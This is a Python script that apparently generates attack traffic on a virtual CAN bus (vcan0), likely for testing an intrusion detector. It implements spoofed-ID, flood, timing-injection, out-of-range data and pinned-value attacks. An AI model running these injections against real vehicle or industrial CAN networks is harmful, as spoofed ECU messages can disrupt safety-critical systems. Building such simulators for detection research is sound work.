import can.interface
import time
import random
import argparse
import json
import sys
from colorama import Fore, Style, init

ROGUE_ID_AUTHORIZED = 0x666        #rogue give the authorized id
NORMAL_INTERVAL = 3.75     
FLOOD_INTERVAL = 1.05   


try:
    bus = can.interface.Bus(interface='socketcan', channel='vcan0')
    init()

except OSError:
    print("Can't bind to vcan0 interface")
    sys.exit(1)


def gen_data(target_id, file_path):
    try:
        with open(file_path, 'r') as f:
            nodes = json.load(f)
            node_cfg = next((n for n in nodes if int(n['id'], 16) == target_id), None)
    except:
        node_cfg = None

    if node_cfg:
        min_lim, max_lim = node_cfg['limits']
    else:
        min_lim, max_lim = -10, 10
    
    val = random.randint(min_lim, max_lim)
    data_bytes = val.to_bytes(1, byteorder='big', signed=True)
    full_data = list(data_bytes) + [0] * 7
    
    return full_data


def send_message(arbitration_id, interval, data_override=None):
    if data_override is not None:
        data = data_override
    else:
        data = gen_data(arbitration_id, "valid_ids.json")

    msg = can.Message(
        arbitration_id=arbitration_id,
        data=data,
        is_extended_id=False
    )
    
    try:
        bus.send(msg)
        single_value = int.from_bytes(msg.data[0:1], byteorder='big', signed=True)
        
        print(
            f"{Fore.YELLOW}Sent: ID={hex(msg.arbitration_id)}\n" 
            f"{Fore.YELLOW}Data={single_value}\n"
            f"{Fore.YELLOW}Interval={interval}s\n"
        )
        time.sleep(interval)

    except can.CanError:
        print("Message NOT sent")

def run_unauth_mode():
    print(f"{Fore.BLUE}STARTING UNAUTHORIZED NODE (ID: {hex(ROGUE_ID_AUTHORIZED)}) ")
    print(f"Rate: {NORMAL_INTERVAL}s")
    
    try:
        while True:
            send_message(ROGUE_ID_AUTHORIZED, NORMAL_INTERVAL)
    except KeyboardInterrupt:
        print("\nStopping unauthorized node.")


def run_flood_mode(file_path):
    print(f"{Fore.BLUE}STARTING FLOOD ATTACK ")
    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16)

    print(f"Targeting (Masquerading): {hex(target_id)}")
    print(f"{Fore.GREEN}Flood Rate: {FLOOD_INTERVAL}s")

    try:
        while True:
            send_message(target_id, FLOOD_INTERVAL)
    except KeyboardInterrupt:
        print("\nStopping flood attack.")

def run_timing_violation(file_path):
    print(f"{Fore.BLUE}Running Injection Attack (timing violation)")

    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16)
        

    print(f"Targeting (Masquerading): {hex(target_id)}")
    

    try:
        while True:
            interval = target_node['interval'] + random.uniform(0.25, 1.5)
            print(f"{Fore.GREEN}Injection Rate: {interval}s")
            send_message(target_id, interval)
    except KeyboardInterrupt:
        print("\nStopping flood attack.")

def run_bad_data(file_path):
    print(f"{Fore.BLUE}Running Bad Data Attack (Range Violation) ")
    with open(file_path, 'r') as f:
        data = json.load(f)
        target_node = random.choice(data)
        target_id = int(target_node['id'], 16) 

    print(f"Targeting (Masquerading): {hex(target_id)}")
    limit_min, limit_max = target_node['limits']
    

    try:
        while True:
            bad_val = random.choice([
                random.randint(-128, limit_min - 1), 
                random.randint(limit_max + 1, 127)
            ])
            bad_bytes = bad_val.to_bytes(1, 'big', signed=True)
            full_data = list(bad_bytes) + [0] * 7

            print(f"{Fore.BLUE}Injecting Bad Value: {bad_val}{Style.RESET_ALL}")
            send_message(target_id, target_node['interval'], data_override=full_data)
    
    except KeyboardInterrupt:
        print("\nStopping.")

def run_deviation_attack(file_path):
    print(f"{Fore.BLUE}Running Deviation Attack (Pinned High/Low) on 0x100")
    
    target_id = 0x100
    interval = 3.0      
    min_lim = -10
    max_lim = 10
    
    pinned_val = random.choice([min_lim, max_lim])
    
    bad_bytes = pinned_val.to_bytes(1, 'big', signed=True)
    full_data = list(bad_bytes) + [0] * 7

    print(f"Targeting: {hex(target_id)}")
    print(f"{Fore.RED}Injecting Pinned Value: {pinned_val} (Continuous){Style.RESET_ALL}")

    try:
        while True:
            send_message(target_id, interval, data_override=full_data)
    except KeyboardInterrupt:
        print("\nStopping deviation attack.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    
    group = parser.add_mutually_exclusive_group(required=True)
    
    group.add_argument(
        "--unauth_id", 
        action="store_true"
    )
    
    group.add_argument(
        "--flood", 
        metavar="FILE", 
        type=str
    )

    group.add_argument(
        "--inject", 
        metavar="FILE", 
        type=str
    )

    group.add_argument(
        "--bad_data",
        metavar="FILE", 
        type=str)
    
    group.add_argument(
        "--deviation", 
        metavar="FILE", 
        type=str)
    

    args = parser.parse_args()

    if args.unauth_id:
        run_unauth_mode()
    elif args.flood:
        run_flood_mode(args.flood)
    elif args.inject:
        run_timing_violation(args.inject)
    elif args.bad_data:
        run_bad_data(args.bad_data)
    elif args.deviation:
        run_deviation_attack(args.deviation)
